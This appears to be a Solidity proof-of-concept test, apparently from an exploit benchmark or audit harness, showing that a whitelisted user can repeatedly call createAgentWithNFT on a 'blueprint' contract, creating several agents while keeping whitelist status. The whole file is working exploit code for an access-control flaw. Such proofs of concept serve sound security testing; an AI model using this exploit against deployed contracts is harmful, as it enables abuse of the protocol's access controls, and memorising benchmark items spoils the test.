// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract SimpleNFT_96_L00_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }
}

contract Exploit_96_L00_r1 is ExhibitHarness {
    SimpleNFT_96_L00_r1 private nft;
    address private attacker;

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = vm.addr(0xA11CE);
        nft = new SimpleNFT_96_L00_r1();

        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);

        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        nft.mint(attacker, 3);

        uint256 beforeCount = blueprint.totalDeploymentRequest();

        _createAgent(attacker, bytes32(uint256(1)), 1);
        _createAgent(attacker, bytes32(uint256(2)), 2);

        bytes32 pid3 = bytes32(uint256(3));
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid3,
            "base64Proposal",
            attacker,
            "https://app.crestal.network",
            3
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedUserRepeatedCreateAgentWithNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.totalDeploymentRequest(), beforeCount + 3, "multiple agents not created");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 1, "whitelist status changed");

        (, , bytes32[] memory ids) = blueprint.getProjectInfo(pid3);
        assertEq(ids.length, 1, "third deployment request missing");
    }

    function _createAgent(address user, bytes32 pid, uint256 tokenId) private {
        vm.prank(user);
        blueprint.createAgentWithNFT(
            pid,
            "base64Proposal",
            user,
            "https://app.crestal.network",
            tokenId
        );
    }
}
